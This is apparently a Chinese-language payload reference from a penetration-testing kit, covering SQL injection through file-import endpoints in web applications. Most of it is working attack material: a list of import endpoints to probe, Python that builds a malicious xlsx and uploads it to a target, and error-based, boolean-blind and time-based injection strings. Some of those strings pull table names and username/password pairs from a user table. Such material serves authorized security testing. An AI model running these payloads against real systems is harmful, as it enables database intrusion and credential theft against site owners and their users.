# payload 原文 · file-import-sqli

> 来源：DJ 原包 file-import-sqli.md，代码块原样搬入（9 块 / 82 行）。
> 用法：`payload形态库.md` 讲形态分类；本文件给**可直接跑的具体变体**。不要通读，按需 grep。


## 1.1 根因：文件内容直接拼接进 SQL

```php
// 漏洞代码模式
$header = $sheet->getCell('A1')->getValue();  // 表头列名
$value  = $sheet->getCell('A2')->getValue();  // 数据值（用户可控）
$sql = "INSERT INTO fa_bed ($header) VALUES ($value)";  // 直接拼接！
```


## 2.1 常见端点命名模式

```text
POST /api/v1/{module}/import          # 通用导入
POST /api/v1/{module}/batch/import     # 批量导入
POST /api/v1/{module}/importData       # 数据导入
POST /api/v1/{module}/upload           # 上传（可能是文件上传也可能是数据导入）
POST /api/v1/{module}/bed/import       # 床位导入（教育系统特定）
POST /api/v1/{module}/student/import   # 学生导入
POST /api/v1/{module}/score/import     # 成绩导入
POST /api/v1/{module}/user/import      # 用户导入
POST /{module}/import                  # 无版本号
POST /admin/{module}/import            # 后台导入
```


## 2.2 从前端 JS 识别导入功能

```javascript
// 搜索前端 JS 中的导入相关关键词
关键词: import, 导入, uploadexcel, uploadexceltemplate, downloadtemplate, batchimport
// 常见前端组件: el-upload (Element UI), a-upload (Ant Design)
// 搜索 accept 属性: .xlsx, .xls, .csv
```


## 2.4 强制探测清单

```text
# 每个命名空间下的 import 端点必须探测
for ns in [所有发现的命名空间]:
    POST /{ns}/import
    POST /{ns}/batch/import
    POST /{ns}/importData
    POST /{ns}/{entity}/import  # entity: student/teacher/user/bed/score/fee
```


## 3.1 使用 openpyxl 生成注入用 xlsx

```python
from openpyxl import Workbook
import io

def create_sqli_xlsx(payload):
    """生成包含 SQL 注入 payload 的 xlsx 文件"""
    wb = Workbook()
    ws = wb.active
    
    # A1 = 表头列名（合法列名，如 name/title/content）
    ws['A1'] = 'name'
    
    # A2 = SQL 注入 payload（数据值，用户可控）
    ws['A2'] = payload
    
    # 保存到内存
    buf = io.BytesIO()
    wb.save(buf)
    buf.seek(0)
    return buf

# 报错注入 payload（注出库名）
payload = "extractvalue(1,concat(0x7e,(select database())))"
xlsx_buf = create_sqli_xlsx(payload)

# 上传
import requests
url = "https://target.com/v1/school_api/bed/import"
files = {'file': ('i.xlsx', xlsx_buf, 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet')}
r = requests.post(url, files=files, verify=False)
print(r.text)
# 响应: {"code":0,"msg":"SQLSTATE[HY000]: General error: 1105 XPATH syntax error: '~hlgzx'"}
#        => 当前数据库 = hlgzx
```


## 3.3 CSV 导入的 payload 构造

```python
# CSV 格式更简单，但同样有效
csv_content = f"name\n{payload}"
# 上传时 Content-Type: text/csv 或 application/vnd.ms-excel
```


## 4.1 报错注入（首选 — 有错误回显）

```sql
-- 注出 MySQL 版本
extractvalue(1,concat(0x7e,(select version())))

-- 注出当前库名
extractvalue(1,concat(0x7e,(select database())))

-- 注出当前用户
extractvalue(1,concat(0x7e,(select user())))

-- 注出表名（遍历）
extractvalue(1,concat(0x7e,(select table_name from information_schema.tables where table_schema=database() limit 0,1)))
-- 递增 limit N,1 遍历全部表

-- 注出表内数据（substring 分段提取，XPATH 错误回显限 32 字符）
extractvalue(1,concat(0x7e,substring((select concat(username,0x7c,password) from fa_user limit 0,1),1,32)))

-- 注出记录数
extractvalue(1,concat(0x7e,(select count(*) from fa_user)))
```


## 4.2 布尔盲注（无错误回显时）

```sql
-- 条件为真时 INSERT 成功（响应正常），为假时 INSERT 失败（响应异常）
-- 注意：布尔盲注会实际写入数据，必须测后清理（铁律 #6/#10）
1 AND (select substr(database(),1,1)='h')
```


## 4.3 时间盲注（无错误回显 + 无布尔差异时）

```sql
-- SLEEP 延迟验证（注意：大响应体需做 baseline 对照）
1 AND SLEEP(3)
```
